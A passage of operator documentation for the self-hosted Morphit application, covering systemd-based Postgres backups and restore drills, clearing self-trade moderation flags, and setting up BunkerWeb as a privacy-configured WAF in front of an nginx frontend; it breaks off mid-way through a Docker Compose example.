The wizard writes `ops/backup/backup.env` to the repo with operator-specific values (the script and systemd units are static and stay generic). The post-install summary prints these install commands:

```
sudo install -m 640 -o root -g morphit ops/backup/backup.env /etc/morphit/backup.env
sudo install -d -m 755 /usr/local/lib/morphit
sudo install -m 755 ops/backup/morphit-backup.sh /usr/local/lib/morphit/
sudo install -m 644 ops/systemd/morphit-backup.service /etc/systemd/system/
sudo install -m 644 ops/systemd/morphit-backup.timer /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-backup.timer
```

**Two preconditions that will otherwise bite you.** The shipped unit runs as `User=morphit`, not root:

- **The env file must be readable by that user.** That is why the install above is `-m 640 -o root -g morphit` and not `-m 600 -o root -g root` — with root-only permissions the script's `[ -r "$BACKUP_ENV" ]` guard fails and the very first `systemctl start` dies with `cannot read /etc/morphit/backup.env`.
- **On a containerized Postgres, that user needs docker.** The dump runs through `docker exec`, so the backup user must be in the `docker` group (`sudo usermod -aG docker morphit`). Docker-group membership is root-equivalent — grant it only on nodes that actually run a containerized DB.

Also: if your backup directory already exists and is owned by **root** — e.g. an earlier root-run backup script created it — hand it to the service user (`sudo chown -R morphit:morphit /home/morphit/backups`), or the dump cannot be written.

**Always prove the first dump.** A backup you have never seen succeed is not a backup; run the `systemctl start` + `journalctl` check below and confirm a real byte count and a real file on disk.

### Clearing a self-trade flag (restoring an account)

The four signals are heuristics, and honest activity can trip them — two accounts created from the same machine and reviewing each other looks, to a detector, exactly like self-dealing. A flagged account loses its reputation card, and its reviews are shown subdued behind a "Not counted toward rating — reviewers flagged as related" pill.

On your server, `sudo morphit-ops` → **Moderation** offers **"Clear a flag (restore an account)"** alongside block and unblock. Pick the signal (or all four), name the two accounts (either order), and confirm. The account is restored immediately — the reputation card returns and the reviews stop being subdued — because every reputation and review query still reads the flag tables and the pair is simply no longer in them.

The clearance is also recorded, and that half matters just as much: the detectors re-run continuously and would re-raise the identical flag on their next pass, so **deleting a flag row on its own appears to work and then silently undoes itself.** A recorded clearance is what makes the restore last; every one of the four detectors honours it. If no flag was there, the clearance is recorded anyway, so the pair is not flagged for that signal later.

**The signals are cleared with different lifetimes, on purpose.**

- **Related accounts (Signal A) — permanent.** It keys on account-*creation* facts: same creator, first activity minutes apart. That evidence is immutable, so a clearance that expired would re-flag the same pair forever on the same unchangeable evidence, and you would be clearing it on a treadmill.
- **Mutual reviews (Signal B) — forgiven, then watched.** It is behavioural, so clearing records a *watermark*: the pair's mutual-review count at that moment. Everything up to the mark is forgiven; the flag re-fires only once they accumulate another full signal's worth beyond it. A pair cleared by mistake is therefore still caught by *new* behaviour, while an honest pair is never re-flagged on the same forgiven history. Note that a fixed time window would do the opposite — it re-flags on the old evidence the moment it expires.
- **One-way pile-on (Signal C) — permanent for that pair.** The reviews between the two accounts are not counted as part of a pile-on again. Other reviewers can still raise one against the same account.
- **Review concentration (Signal D) — forgiven, then watched,** like Signal B: the pair is flagged again if they keep reviewing only each other beyond the concentration that was forgiven.

Because a pair that trips one signal usually trips another, the menu offers **"ALL signals for this pair"** as the leading option; after a clearance it says how long each one lasts, and the clearances list shows each one's lifetime (`permanent`, or `watched beyond N mutual reviews` / `watched beyond N reviews`).

Clearances are instance-local, like blocking: nothing is broadcast, and no other instance's view of those accounts changes. **Undo a clearance**, in the same menu, lists the clearances in force (newest first) with their lifetimes; pick one and confirm (the default is No). Undoing makes the pair eligible for flagging again at the detector's next pass, if their activity still warrants it — it does not re-raise a flag by hand.

**Then let `morphit-ops health` watch it for you.** Since v1.8.9 the health report carries a `Backups` line beside `Services` and `Canary`:

```
  Backups   ✓ fresh
      Newest dump:   morphit-20260722-042219.sql.gz (398K, 13h ago)
      a recent dump is on disk
```

The states are worth knowing, because they are not all equally bad:

- `✓ fresh` — a dump landed within the last 36 hours (wide enough to absorb the timer's randomised delay).
- `⚠ stale` — the newest dump is older than that, so at least one nightly run was missed.
- `✗ failing` — one of three things: the unit is in systemd's `failed` state, **the timer fired more recently than the newest dump** (a run executed and produced nothing), or **the newest dump is too small to be a dump at all**. The second case is the shape of the v1.8.4–v1.8.7 dash bug, where the timer ran faithfully every night and silently wrote nothing. The third is its successor, fixed in v1.8.10 and described below — a dump that is perfectly *recent* and completely useless.
- `✗ missing` — configured, but no dump has ever been written.
- `○ not-configured` — no `/etc/morphit/backup.env`. Running your own backup instead is a legitimate choice, so this is reported neutrally rather than as a fault.
- `⚠ unreadable` — the CLI could not read the env file or the backup directory. Note this is deliberately **not** reported as "missing": `backup.env` is `640 root:morphit` and the dump directory is `700 morphit:morphit`, so another user genuinely cannot look. Run as the morphit user (or with sudo) to see freshness.

A manual `systemctl start` does not update the timer's last-trigger, so a hand-run dump never reads as a failure.

### A failed dump is no longer kept (v1.8.10)

Through v1.8.9 the backup script could report success on a dump that had failed. POSIX `sh` has no `pipefail`, and Debian/Ubuntu build `dash` without it, so `pg_dump | gzip` reported **gzip's** exit status — zero — even when `pg_dump` had died. The emptiness guard could not catch it either, because gzip of a failed dump is still a valid ~20-byte file. A refused database connection therefore wrote 20 bytes, renamed it to a real backup filename, printed `wrote … (20 bytes)` and exited 0. The freshness check above then reported it as `✓ fresh`, because it genuinely was the newest file.

From v1.8.10 the script captures `pg_dump`'s own exit status through a file the pipeline cannot swallow, and compares the result against what the same pipeline produces for an empty dump. A failed or empty dump is deleted and the run exits 4 with the real reason. Separately, `morphit-ops health` now reports any newest dump under 1 KiB as `✗ failing` rather than `fresh` — the indexer schema alone compresses to tens of kilobytes, so a legitimate dump is never close to that floor.

**What this means if you are upgrading.** If your database has an intermittent problem, you may now see backup failures where you previously saw silent success. That is the fix working, not a new fault — those runs were already failing, you were just not being told. Two things are worth doing once:

```bash
# 1. Re-install the script so the box runs the fixed version.
sudo install -m 755 ops/backup/morphit-backup.sh /usr/local/lib/morphit/

# 2. Look for fragments left by the old behaviour, and delete any you find.
#    A real dump is tens of KB at minimum; anything in the tens of BYTES is
#    a failed run that was banked as a restore point.
ls -lS /home/morphit/backups | tail -20
```

Then run `morphit-ops health` and confirm the **Backups** line reports a plausible size alongside the age.

The script is installed to `/usr/local/lib/morphit/morphit-backup.sh` (NOT executed in-place from the repo). This decouples the systemd unit from the operator's repo location: the unit's `ExecStart` is hardcoded to the stable system path, so it works regardless of whether the repo is at `/home/morphit/morphit`, `/opt/morphit`, or anywhere else. When `git pull` brings in script changes, the operator re-runs just the `sudo install -m 755 ops/backup/morphit-backup.sh ...` command.

### Containerized Postgres (Docker-aware backups)

If your Postgres runs inside a **Docker container** (a BunkerWeb or `docker-compose` stack — there's no `pg_dump` on the host, and the DB isn't on a host socket), the backup dumps **through the container**:

```
docker exec "$DB_CONTAINER" pg_dump -U "$DB_USER" "$DB_NAME" | gzip > backup.sql.gz
```

driven by one field in `/etc/morphit/backup.env`:

```
DB_CONTAINER=bunkerweb-db-1   # an example name; set → docker-exec path; empty → host pg_dump
```

**You do not set this by hand.** `morphit-ops init` and **every** `morphit-ops upgrade` auto-detect a containerized Postgres and fill `DB_CONTAINER` for you — detection is name-agnostic (it finds a running Postgres-family container that actually hosts the morphit database via the same trust/peer path the backup will use, never a hard-coded name). `DB_NAME` and `DB_USER` are likewise **derived from your `MORPHIT_INDEXER_DATABASE_URL`** at setup (init and harden), so a non-standard box — e.g. a BunkerWeb DB on `morphit_user`/`morphit_db` — is backed up correctly without any hand-editing; probing the container under the real identity also makes detection a provable match rather than a best-guess. On the container path, `pg_dump` runs *inside* the container against its own local socket, so `DB_HOST`/`DB_PORT` are ignored and no password is needed (container-local trust/peer auth).

If you set up backups **before** this became automatic and your DB is containerized, the daily backup was quietly dumping the host (capturing nothing). The next `morphit-ops upgrade` detects that drift and prints the exact one-line fix, e.g.:

```
sudo sed -i 's/^DB_CONTAINER=.*/DB_CONTAINER=bunkerweb-db-1/' /etc/morphit/backup.env
sudo systemctl start morphit-backup.service   # test it now
journalctl -u morphit-backup.service -e
```

The backup user must be able to run `docker` (in the `docker` group); if `DB_CONTAINER` is set but `docker` isn't reachable, the script loud-fails rather than silently falling back to a host dump of the wrong (or empty) database. Restoring a containerized DB likewise goes through the container — see the restore drill below.

### Why systemd timer (not cron)

- Failures land in `journalctl -u morphit-backup.service` alongside Morphit's other service logs.
- `Persistent=true` means a missed run (laptop suspended at 04:00, server rebooting) fires when the timer is next active — daily-ish becomes daily.
- `RandomizedDelaySec=30m` smears wakeup across operators in a fleet, so a coordinated 04:00:00 hammer doesn't hit Blurt RPCs simultaneously (the indexer might be mid-poll when the dump starts).
- `OnFailure=` directives can email or page on a failed backup (operator wires this to their existing alert chain).

### Why backup.env lives in /etc, not the repo

The systemd service runs as the `morphit` system user with hardening directives (`ProtectSystem=strict`, `ProtectHome=read-only`, `NoNewPrivileges=true`). For a service like that, the operator config file at `/etc/morphit/backup.env` is the standard pattern:

- Root-owned 600, so a compromised application user can't tamper with the backup target dir.
- Survives a `git pull` (the wizard writes to the repo, but the deployed copy lives outside).
- Operator can change retention days or backup dir without touching the repo or restarting anything — the script reads the env file at the start of each run.

The wizard does not write to `/etc` directly because it runs as the operator user (no sudo). It writes to the repo path, prints the install commands above, and the operator runs those once.

### Verifying

```
systemctl list-timers morphit-backup.timer
journalctl -u morphit-backup.service --since '1 day ago'
ls -lh /home/morphit/backups
```

If the most recent backup is older than 26 hours, something's wrong — start with `journalctl -u morphit-backup.service -e` to see the last failure.

### Quarterly restore drill

A backup that's never been tested isn't a backup. Once a quarter, restore the most recent backup to a throwaway database and diff the orderbook count against production:

```
createdb morphit_indexer_test
gunzip < /home/morphit/backups/morphit-YYYYMMDD-HHMMSS.sql.gz | psql morphit_indexer_test
psql morphit_indexer_test -c "SELECT COUNT(*) FROM orders WHERE status = 'live'"
psql morphit_indexer      -c "SELECT COUNT(*) FROM orders WHERE status = 'live'"
dropdb morphit_indexer_test
```

The two counts should be within ±1 (some orders may have expired between the snapshot and "now"). If they differ by more than that, your backups aren't capturing complete state — investigate before trusting the backups for real recovery.

If your Postgres is containerized (`DB_CONTAINER` set), run the same drill **through the container** — the dump was taken that way, so restore it that way:

```
docker exec "$DB_CONTAINER" createdb -U "$DB_USER" morphit_indexer_test
gunzip < /home/morphit/backups/morphit-YYYYMMDD-HHMMSS.sql.gz | docker exec -i "$DB_CONTAINER" psql -U "$DB_USER" morphit_indexer_test
docker exec "$DB_CONTAINER" psql -U "$DB_USER" morphit_indexer_test -c "SELECT COUNT(*) FROM orders WHERE status = 'live'"
docker exec "$DB_CONTAINER" dropdb -U "$DB_USER" morphit_indexer_test
```

(Substitute your real `DB_NAME`/`DB_USER` from `/etc/morphit/backup.env`.)

### Off-server replication

The local timer keeps a 30-day rolling backup. If the server burns down, you lose those too. For off-site copies, `REMOTE_DESTINATION` in `/etc/morphit/backup.env` (§37.12) pushes each backup with rsync. The simplest add-on cron runs 30 minutes after the dump, giving the .partial file time to land:

```
30 4 * * * rsync -az --delete /home/morphit/backups/ user@backup-host:/path/to/morphit/
```

### What this does NOT cover

- The relay's active key (the keystore at `MORPHIT_RELAY_ACTIVE_KEY_FILE`, `/etc/morphit/relay.keystore` on a guided install) — back up separately, see §9 "Paper-key backup protocol" for the secure off-server pattern.
- Push subscriptions: their rows are left out of the dumps on purpose.
- Encryption at rest of the backup directory itself — operator's choice (filesystem-level LUKS on the backup partition is the simplest pattern).
- Verifying that the off-server copy is intact — rsync's `--checksum` or rclone's `verify` should be added to the off-server cron if losing both copies would be catastrophic.

---

## 32. BunkerWeb — recommended WAF / reverse-proxy hardening

[BunkerWeb](https://www.bunkerweb.io) is an open-source AGPLv3-licensed reverse proxy with built-in Web Application Firewall (WAF) features. Same license as Morphit; no licensing concern. **Recommended for any public-facing Morphit instance** — the morphit repo ships a canonical, tested-shape BunkerWeb deployment at `ops/bunkerweb/` (paralleling `ops/nginx/`, `ops/systemd/`, etc.).  Copy + edit + `docker compose up -d` and you have a WAF-fronted instance with OWASP CRS at paranoia 3, anti-`Referer: none` on the invite endpoint, real-IP forwarding wired correctly to the relay's trusted-proxy chain, and a fixed Docker network CIDR (`172.20.0.0/16`, inside the `172.16.0.0/12` pool the relay and indexer trust by default, so no trusted-proxy setting is needed).

The Ansible playbook's `bunkerweb` role deploys this directory verbatim.  Operators not using Ansible follow the Quick Start in `ops/bunkerweb/README.md`.

**Canonical topology (what `ops/bunkerweb/` ships):** `client ──TLS──> bunkerweb ──> frontend nginx ──> host relay (8080) / indexer (8081)`. BunkerWeb is the only public entry — it terminates TLS, runs the WAF + rate limits, sets the real client IP, then proxies EVERY path (a single `REVERSE_PROXY_HOST=http://frontend:8088`) to a lightweight `frontend` nginx container. That container serves the built SvelteKit site for page routes AND reverse-proxies the API paths (`/v1/`, `/relay/`, `/rss/`, and the SSE `.../stream` paths) to the relay + indexer on the host — its routing mirrors `ops/nginx/web.conf` minus TLS (see `ops/bunkerweb/frontend/nginx.conf`); it sends the security headers itself, because Tor/I2P visitors reach it directly. Doing all the static-serving + SPA fallback + per-path proxy + SSE in one nginx is far easier to get right than expressing it in BunkerWeb env vars. The relay + indexer therefore bind on an address the Docker bridge can reach (NOT loopback-only — a `127.0.0.1` bind is unreachable from the `frontend` container and every proxied call 502s); UFW's default-deny keeps the public out and the `bunkerweb` role adds an allow for the `172.20.0.0/16` bridge CIDR only. The illustrative BunkerWeb env-var snippets further down show BunkerWeb's setting shapes; the authoritative morphit config is `ops/bunkerweb/` + its `README.md`.

**Why `:8088` (v1.20.0).** The frontend listens on two ports. `:8088` is BunkerWeb's edge listener: only a request arriving there from Docker's address pool (`172.16.0.0/12`) may name the visitor, by BunkerWeb's `X-Real-IP`. Everything else — Tor/I2P through the port published on the host's `127.0.0.1` (→ `:80`), or any other container on the bridge — is keyed on its own socket address, so a Tor visitor coming in through the bridge gateway can never inject an `X-Real-IP` and pick a rate-limit bucket. `:8088` must never be published, and no Tor/I2P proxy may point at it. `morphit-ops upgrade` switches an installed BunkerWeb whose `REVERSE_PROXY_HOST` still sends to this frontend on `:80` — only once the frontend serves this release's config, and it checks the site still answers afterwards; if it cannot switch, it says why in a calm note. A BunkerWeb left on `:80` fails safe: every clearnet visitor shares one bucket.

**What the upgrade does to the web containers (v1.20.0).** It finds BunkerWeb by image (`bunkerity/bunkerweb`, publishing 443), never by name; a plain-nginx edge, several candidates or a non-Compose container are left alone with a calm note. It recreates only the edge, a scheduler reading the same env file, and the frontend (`up -d --no-deps` with every `-f` file and the recorded `--env-file`), finishes within 120 s, and restores the files byte for byte if stopped mid-change. BunkerWeb keeps no Docker log and its `LOG_FORMAT` names no visitor address — unless CrowdSec reads its log (or that cannot be checked), when it keeps a `local` 5 MB × 1 log and the address, so CrowdSec keeps working. To watch BunkerWeb live with nothing stored: `sudo docker attach --no-stdin --sig-proxy=false bunkerweb` (Ctrl-C detaches).

> **Concurrent-connection caps for the chat SSE paths (`/v1/chat/:a/:b/stream`, `/v1/chat-activity`).** The indexer rate-limits opening these streams (the `list` tier) and caps open streams itself (24 per client, 2,000 in total, 1,500 for all Tor/I2P visitors together — of which at most 1,000 without a ticket — and since v1.21.14 12 per account for a ticketed chat stream through that shared path, `apps/indexer/src/api/streamCaps.ts`; both chat streams also need a ticket signed by the account, §24). The relevant DoS surface here is not request *rate* but concurrent-connection *count*: one client (or a botnet) holding thousands of open streams. So the proxy in front of the indexer must enforce a **per-IP concurrent-connection cap** on those paths — BunkerWeb's connection-rate + slow-loris guards cover the common case; if you want an explicit ceiling, the `frontend` nginx (`ops/bunkerweb/frontend/nginx.conf`) is the natural place for an nginx `limit_conn` zone keyed on the real client IP scoped to the `.../stream` and `/v1/chat-activity` locations (a generous cap — e.g. a few dozen per IP — so legitimate multi-tab / multi-device users are unaffected while a single source can't exhaust connection slots). This does not touch fast-path latency: the stream itself is server-push, and the cap only bounds how many streams one source may hold open at once. If you run WITHOUT BunkerWeb, this cap is your responsibility to add at whatever proxy fronts the indexer.

**`sudo morphit-ops bunkerweb`**, on your server (menu: "Web firewall (BunkerWeb): install / status"), finds BunkerWeb and its scheduler by their image, not by container name, and says whether they are running and healthy (exit code `0` when running, `1` otherwise, so it suits monitoring). When they run, it prints how to watch, restart or stop them, and changes nothing. When Docker does not answer, it says so, shows Docker's own words and how to look at Docker, and offers no install. A BunkerWeb that runs from its own setup (not the shipped `/etc/bunkerweb`) is never given a second copy: the command prints how to start that one. With `--json` or `--status`, or without a terminal, it is **read-only**: it reports status and prints the bring-up commands, nothing more. If the shipped BunkerWeb **isn't up yet and you're at an interactive terminal**, it offers a **guided, ELI5 installer** that confirms before each step: it copies the shipped `ops/bunkerweb/` config into `/etc/bunkerweb` (never clobbering an existing config), prompts for your domain (`SERVER_NAME`) and validates it, guards against the missing-TLS-certificate crash-loop (it stops and points you at `morphit-ops ssl` first if the cert isn't there yet), then runs `docker compose pull` and `docker compose up -d` and re-verifies. BunkerWeb's Docker images are pulled from BunkerWeb's own registry; Morphit ships only the config, not the images.

Reasons you might NOT want BunkerWeb:

- **Small private instance with a single-operator audience** — the added complexity isn't worth the marginal defense.
- **Tor-only or Lokinet-only deployment** — squatters typically don't route through anonymity networks; the .onion path has natural friction (§38.6 item a) and adding a WAF in front of an onion service complicates the routing.
- **Resource-constrained VPS** (<1 GB RAM) — BunkerWeb + scheduler containers add ~150–250 MB resident.

For everyone else, deploy it. Reasons it's the default recommendation:

- OWASP-Top-10 protection out of the box (SQL injection, XSS, path traversal, etc.) without writing nginx ModSecurity rules.
- Curated bot lists + behavioral detection layered on top of basic User-Agent blocking.
- Slow-loris guards, connection-rate limits, per-IP rate limiting.
- One place for HTTPS certs, request rate limits and OWASP rule tuning.
- (Its country and ASN blocking stays off on every Morphit instance: no
  instance turns visitors away by where they are.)

### Caching the update surface — `/service-worker.js` + `verify.json` (why the update snackbar may not appear)

The in-app **"Load it now" update snackbar** that prompts users to reload after you deploy depends on two files always being served **fresh**:

- **`/service-worker.js`** — the browser refetches it on every update check (the app registers the worker with `updateViaCache: 'none'`, so it never uses the *browser's* HTTP cache for it), and a byte-changed worker is exactly what raises the snackbar. The build embeds a per-deploy version hash, so the file changes on every release.
- **`verify.json`** — this build's version + per-file hash manifest. The app's belt-and-suspenders **update-version poll** and the **"About this instance" auto-verify** both read it.

`updateViaCache: 'none'` only stops the *browser* from answering from its own cache — it does **not** stop an upstream cache. If **BunkerWeb's edge cache (or any CDN in front) serves `/service-worker.js` stale**, the browser receives the *old* worker on the network fetch, no update is detected, and the snackbar never appears — on mobile **and** desktop. A stale `verify.json` likewise makes the app think it's already up to date.

**The shipped configs now mark both `no-cache`** so BunkerWeb and the browser always revalidate:

- `ops/bunkerweb/frontend/nginx.conf` (the container BunkerWeb proxies to) has `location = /service-worker.js` and `location = /verify.json` blocks emitting `Cache-Control: no-cache`, AND `docker-compose.yml` now **bind-mounts** that file into the container (the Dockerfile `COPY` is a baked fallback the mount overrides). So config changes deploy like build changes: pull the new source, then **restart** the container — `morphit-ops upgrade` already `docker restart`s it, so the no-cache blocks ride along on a normal upgrade with no image rebuild. **One caveat for instances deployed BEFORE the mount was added:** a plain restart won't attach a *new* volume to an already-running container, so run `docker compose up -d frontend` **once** (recreates it with the mount); after that, restarts/upgrades pick up config changes automatically. (Fresh installs get the mount from the first `docker compose up -d`.) The app-side update poll does NOT depend on any of this — it ships in the web build, which `morphit-ops upgrade` redeploys — so the update snackbar works after a normal upgrade regardless; the no-cache config additionally keeps the service worker itself fresh.
- `ops/nginx/web.conf` (bare-metal) has the equivalent blocks (with a full security-header re-emission, since `add_header` in a `location` drops inherited headers — see the comment there; the hand-paste example in `RUN-A-MORPHIT-NODE.md` uses the shorter `expires -1` form, which sets `no-cache` without that footgun).

BunkerWeb passes an upstream `Cache-Control: no-cache` through and honors it for its own caching, so the frontend-container block is sufficient — you do **not** need a separate BunkerWeb cache rule. (If you have explicitly enabled BunkerWeb's `USE_CACHE`, confirm it isn't configured to override upstream cache directives for these two paths.)

**Never let an edge cache override the indexer's `/v1/` cache headers.** The read API sets `Cache-Control` per response and the value is load-bearing. In particular, `GET /v1/profiles` (the batch profile lookup behind every avatar + display name) names accounts, so it is always sent `no-store` (VT3-6) — an account without a profile in that answer is normally just indexer lag in the 1–2 block window after that account broadcast its profile op or signed up. If a proxy or CDN caches that response anyway, the affected users' display names fall back to `@account` and their avatars to the identicon, and (since the client's in-memory cache is cleared by a reload but the browser's disk cache is not) **a page refresh does not fix it** — only a hard reload does. Proxy `/v1/` through untouched.

> The app no longer relies *solely* on the service-worker byte-diff: the update-version poll compares `verify.json`'s deployed version to the running bundle's version — first once the page has loaded and the browser is idle, then every five minutes and on tab-foreground, never closer than two minutes apart (v1.20.2: the file is ~80 KB on the wire) — and surfaces the snackbar on a mismatch even if a proxy served the worker stale. The `no-cache` config above is still the right fix — it keeps the worker itself updating promptly and the poll cheap — but the two together mean the prompt appears regardless of proxy quirks.

**Beta gate note:** if you front the beta site with HTTP Basic Auth, **exempt `/verify.json`** from the auth (e.g. `auth_basic off;` inside its `location` block) so the version poll and auto-verify can read it. The poll sends the visitor's existing credentials, so it works through the gate either way, but the exemption is what lets the "About this instance" auto-verify succeed instead of reporting "Could not auto-verify."

#### Missing files, fonts and the opener policy (v1.20.2)

Three more rules in both shipped configs (`ops/bunkerweb/frontend/nginx.conf`, `ops/nginx/web.conf`), checked on a real nginx by `scripts/static-soft-404-smoke.ts`:

- **A missing file is a 404.** Anything under `/.well-known/`, and any file name with a file extension at the top level or in `/fonts/`, `/icons/`, `/splash/`, `/brand/`, is served if it exists and answered `404` if not. Before, it got the app's page (`200`, HTML), so crawlers and PageSpeed were told /.well-known/ai-catalog.json, /ads.txt and /favicon.ico exist and are web pages ("malformed JSON"). Page links (`/en/orders/…`) and the proxied paths (`/v1/`, `/rss/`, `/ipfs/`, …) are unaffected.
- **Fonts are cached a month** (`Cache-Control: public, max-age=2592000`): they never change within a release and every page uses them, so the browser no longer revalidates them on every page.
- **`Cross-Origin-Opener-Policy: same-origin`** on every answer: a window of another site that a Morphit page opens, or that opened it, gets no handle to it.

On a Docker install `morphit-ops upgrade` rebuilds the frontend container from this release's config when the running one still answers a missing file with the app page (the same check-and-rebuild it does for the visitor-address forwarding; zero-clearnet instances included, since Tor and I2P reach that same container). A bare-metal `web.conf` is yours to update: copy the new blocks in.

#### If your reverse proxy serves the build directly (single-nginx topology)

The two shipped nginx configs above assume the **canonical two-container split** — BunkerWeb terminates TLS and reverse-proxies to a *separate* `frontend` nginx that serves the static build, and the no-cache blocks live in that frontend's `nginx.conf`. Some instances instead run a **single nginx that does everything**: it terminates TLS, serves `/usr/share/nginx/html` directly, AND proxies `/relay/`, `/v1/`, `/rss/` to the host. (Tell-tale: `docker ps` shows one edge container bound to `:80` and `:443` and there is no separate `frontend` service; `docker exec <edge> nginx -T` shows `root /usr/share/nginx/html;` alongside your `proxy_pass` blocks.) In that topology the shipped `ops/bunkerweb/frontend/nginx.conf` is **not** the file serving `/service-worker.js` and `/verify.json`, so its no-cache blocks never apply — and the update prompt silently breaks even though the repo "has" the fix. This is the single most common way a hand-rolled node ends up with a stale-worker problem.

Put the blocks in **the server config that actually serves the build** — the same one holding your `location /`, `/relay/`, and `/v1/` blocks — inside the port-443 `server { … }`:

```nginx
location = /service-worker.js {
    add_header Cache-Control "no-cache" always;
    try_files $uri =404;
}
location = /verify.json {
    add_header Cache-Control "no-cache" always;
    try_files $uri =404;
}
```

**Header-inheritance caveat.** The instant you add ANY `add_header` inside a `location`, nginx stops applying the `add_header` directives set higher up — so a bare version of the blocks above strips the CSP and HSTS headers from those two responses. If your server block sets CSP/HSTS via `add_header`, re-emit them inside each block so the two paths stay identical to every other response:

```nginx
location = /service-worker.js {
    # re-emit the SAME Content-Security-Policy + Strict-Transport-Security
    # add_header lines your server block already uses (copy them verbatim), then:
    add_header Cache-Control "no-cache" always;
    try_files $uri =404;
}
```

(For a script file and a small JSON blob the missing CSP/HSTS is low-risk — the document's CSP and the domain's HSTS ride on the real navigations — but re-emitting is tidy and avoids surprises in a header audit.)

Then reload the container so nginx re-reads the config, and **verify the headers flipped** — this is the confirmation the fix is live:

```
docker exec <your-edge-container> nginx -t     # syntax check before restarting
docker restart <your-edge-container>
curl -sI https://yourdomain.com/service-worker.js | grep -i cache-control
curl -sI https://yourdomain.com/verify.json       | grep -i cache-control
```

Both must show `cache-control: no-cache`. Until they do, a stale service worker can persist on a visitor's device indefinitely and they never receive a deploy until they hard-refresh — which almost no one does.

### What BunkerWeb adds on top of Caddy/nginx


| Feature | Caddy / nginx alone | BunkerWeb |
|---|---|---|
| HTTPS auto-renewal | Caddy yes; nginx via certbot | yes (built-in) |
| OWASP Top-10 rules | nginx via ModSecurity (manual config); Caddy via plugins | built-in |
| Bot detection | basic User-Agent blocking | curated bot lists + behavioral |
| Rate limiting | per-IP, per-route | per-IP, per-route |
| DDoS mitigation | per-IP rate limit only | per-IP + connection-rate + slow-loris + body-size guards |
| Web UI | none | yes |

Each layer is additive to Morphit's own defenses (signup-drain stack §18, indexer abuse mitigation, etc.). BunkerWeb does NOT replace any of those — it's a perimeter shield that catches generic web attacks before they reach the Morphit stack at all.

### Architecture choice

**Option A — BunkerWeb instead of Caddy.** Simplest, and what `ops/bunkerweb/` ships: BunkerWeb terminates TLS and proxies everything to the `frontend` nginx container (canonical topology above), which serves the static build + proxies the API paths to the indexer/relay on the host. Use this if you're starting fresh.

**Option B — BunkerWeb in front of Caddy.** Use if you're already running Caddy and want to add WAF without changing the existing config. Slightly higher latency (~1-2ms per request from the second hop). Caddy listens on `127.0.0.1:8443`, BunkerWeb proxies to it from port 443.

### Linux install (Option A)

The official packages support Debian, Ubuntu, RHEL, Fedora. See https://docs.bunkerweb.io/latest/install for current install steps. After install, the configuration shape:

```yaml
# /etc/bunkerweb/variables.env (operator-tuned)
SERVER_NAME=morphit.example.com
USE_REVERSE_PROXY=yes
REVERSE_PROXY_URL=/
REVERSE_PROXY_HOST=http://127.0.0.1:3000  # the apps/web dev server, OR
                                          # the static-build path if served by nginx
# Pass the site's own error answers (JSON with a reason) through instead
# of BunkerWeb's error page — the app reads them (a 404 "no chat key yet",
# a 400 chain refusal). Required.
REVERSE_PROXY_INTERCEPT_ERRORS=no
# TLS: the host's certbot gets the certificate (§35); BunkerWeb's own
# Let's Encrypt client stays off.
AUTO_LETS_ENCRYPT=no
USE_CUSTOM_SSL=yes
CUSTOM_SSL_CERT=/etc/letsencrypt/live/morphit.example.com/fullchain.pem
CUSTOM_SSL_KEY=/etc/letsencrypt/live/morphit.example.com/privkey.pem
USE_LIMIT_REQ=yes
LIMIT_REQ_RATE=10r/s
USE_BAD_BEHAVIOR=yes
BAD_BEHAVIOR_STATUS_CODES=401 405 444
USE_MODSECURITY=yes
MODSECURITY_CRS_VERSION=4
# Off in Morphit: each one tells a third party about your visitors, or
# keeps their addresses (metrics).
USE_BUNKERNET=no
USE_DNSBL=no
USE_BLACKLIST=no
USE_WHITELIST=no
USE_GREYLIST=no
SEND_ANONYMOUS_REPORT=no
USE_METRICS=no
USE_REVERSE_SCAN=no
USE_ANTIBOT=no
# No Morphit instance blocks by country.
BLACKLIST_COUNTRY=
WHITELIST_COUNTRY=
```

**What Morphit turns off, and why.** BunkerWeb (1.5 and 1.6 alike) turns several features
on by default that disclose visitors to someone else: BunkerNet (every
blocked request, with the visitor's address, URL and headers, sent to
api.bunkerweb.io), DNSBL (every visitor address looked up at Spamhaus,
SORBS and blocklist.de), the black/white/greylist plugins (a reverse-DNS
query for every visitor, and Tor users turned away with 403 from a
Tor-exit list) and the anonymous usage report. The shipped template
(`ops/ansible/roles/bunkerweb/templates/bunkerweb.env.j2`) turns all of
them off, and `morphit-ops upgrade` turns them off on installed servers,
then checks the settings BunkerWeb really runs with. Reverse scan
(`USE_REVERSE_SCAN`, which would connect back to each visitor's address) and
plugin downloads (`EXTERNAL_PLUGIN_URLS`) stay off, and BunkerWeb's own
Let's Encrypt client is off (`AUTO_LETS_ENCRYPT=no`; the host's certbot gets
the certificate). Four of BunkerWeb's daily jobs reach the internet whatever
the settings say: GeoIP databases from db-ip.com, its release list from
api.github.com, and "preview" Pro plugins from assets.bunkerity.com (code it
downloads and installs, even without a licence). Morphit's compose files
mount its own job lists over the scheduler's
(`ops/bunkerweb/scheduler/1.6/` for BunkerWeb 1.6.19 and 1.6.20; `ops/bunkerweb/scheduler/`
for a server still on 1.5.10): those jobs are gone, and the GeoIP files come
from the BunkerWeb image itself (nothing uses them: Morphit has no country
or ASN rules). `morphit-ops
upgrade` adds the same mounts on installed servers and checks, inside the
scheduler and in its log, that the jobs no longer run. With the Linux
packages, copy the files for your version: `jobs-plugin.json` to `/usr/share/bunkerweb/core/jobs/plugin.json`,
`mmdb-local.py` (executable) to `/usr/share/bunkerweb/core/jobs/jobs/` and
`pro-plugin.json` to `/usr/share/bunkerweb/core/pro/plugin.json`, again after
each BunkerWeb package upgrade. BunkerWeb then contacts no one. The antibot challenge is off too: it is
site-wide in BunkerWeb 1.5 (1.6 can limit it to some addresses), so it would
challenge every visitor and break the JSON API.

Tune `LIMIT_REQ_RATE` for your traffic. The `10r/s` in the example above is conservative — typical Morphit instances see a handful of orderbook fetches per second per browser, which fits. BunkerWeb counts it per visitor AND per file, on every address no other rule matches: never set it below `3r/s` there, because a first visit fetches some script files three times within a second (the page, the offline cache, the tamper check). The standard install leaves the site's own files unlimited and keeps `2r/s` only for IPFS, RSS and MCP (`ops/bunkerweb/README.md`).

### Docker install

If you're already running Morphit in Docker (see §33), BunkerWeb has official images. BunkerWeb 1.6 is two containers: the instance (nginx) and its scheduler, which holds the settings and the database and sends the instance its configuration. The full stack Morphit ships is `ops/bunkerweb/docker-compose.yml`; the core of it:

```yaml
services:
  bunkerweb:
